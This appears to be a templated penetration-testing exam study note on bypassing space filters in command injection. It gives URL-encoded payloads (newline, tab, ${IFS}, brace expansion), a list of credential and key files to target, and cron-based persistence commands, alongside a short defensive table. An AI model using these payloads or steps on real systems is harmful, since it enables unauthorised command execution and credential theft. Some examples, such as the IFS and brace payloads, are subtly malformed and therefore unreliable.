---
tags:
  - cpts
  - penetration-testing
  - "Space Filter Bypass"
date: "{{DATE}}"
status: complete
difficulty: intermediate

---

# Space Filter Bypass Techniques

> **🎯 Objective:** Learn and apply techniques to bypass space filters in command injection attacks.

---

## 📋 Overview

Space characters are commonly blacklisted in input validation filters, especially when the expected input shouldn't contain spaces (like IP addresses). This section demonstrates multiple methods for achieving command separation without using actual space characters.

**Focus:** Practical space filter evasion methods with hands-on exploitation examples.

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
# Confirm newline character works as injection operator
ip=127.0.0.1%0a
```

### Service-Specific Enumeration
```bash
# Test space bypass methods
ip=127.0.0.1%0awhoami%09    # Tab
ip=127.0.0.1%0awhoami${IFS} # IFS
ip=127.0.0.1%0a{whoami}     # Brace expansion
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Space character blacklisted in input validation filters | High | Medium-High |
| Newline character works as injection operator | Low | Medium-Low |
| Tab characters not included in blacklist | Low | Medium-Low |
| IFS variable bypasses space filter | Medium | High |

### Misconfiguration Checklist
- [ ] Space character blacklisted but newline allowed
- [ ] Tab characters not filtered out
- [ ] IFS variable usage is permitted

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Bypassing Space Filters Using Tab Characters
```bash
# Original (blocked): ip=127.0.0.1%0a%20whoami
# Tab bypass: ip=127.0.0.1%0a%09whoami
ip=127.0.0.1%0a%09whoami
```

### Attack Vector 2: Bypassing Space Filters Using IFS Variable
```bash
# Original (blocked): ip=127.0.0.1%0a%20whoami
# IFS bypass: ip=127.0.0.1%0awhoami${IFS}whoami
ip=127.0.0.1%0awhoami${IFS}whoami
```

### Attack Vector 3: Bypassing Space Filters Using Brace Expansion
```bash
# Original (blocked): ip=127.0.0.1%0a%20whoami
# Brace expansion bypass: ip=127.0.0.1%0a{whoami}
ip=127.0.0.1%0a{whoami}
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Example command for privilege escalation
sudo -l
```

### Persistence & Lateral Movement
```bash
# Example commands for persistence and lateral movement
echo 'command' > /etc/cron.d/persistent_command
ssh-copy-id user@target_ip
```

---

## 🗺️ Exam Mental Model

```text
Space Filter Bypass Techniques:
- Tab Characters: %09
- IFS Variable: ${IFS}
- Brace Expansion: {cmd,arg}
- Vertical Tab: \v (%0b)
- Form Feed: \f (%0c)
```

> [!SUCCESS] Space Filter Rule of Thumb
> Use tab characters and IFS variable as primary methods for bypassing space filters.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Command Injection with Tab Characters | Monitor for `%09` in HTTP requests | Implement strict input validation |
| Command Injection with IFS Variable | Check for `${IFS}` usage | Restrict environment variable access |
| Command Injection with Brace Expansion | Look for `{cmd,arg}` patterns | Disable brace expansion if not needed |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Space characters are often blacklisted in input validation filters.
> 2. Newline character (`\n` / `%0a`) can be used as an injection operator.
> 3. Tab characters and IFS variable provide reliable methods to bypass space filters.

---

## 🔗 Related Topics

- [[Command Injection]]
- [[Input Validation Filters]]
- [[Space Character Blacklisting]]

---

## 🧪 Practice

- [ ] HTB Room: Space Filter Bypass
- [ ] CTF Challenge: Command Injection with Tab Characters
- [ ] Reproduce exploit manually without tools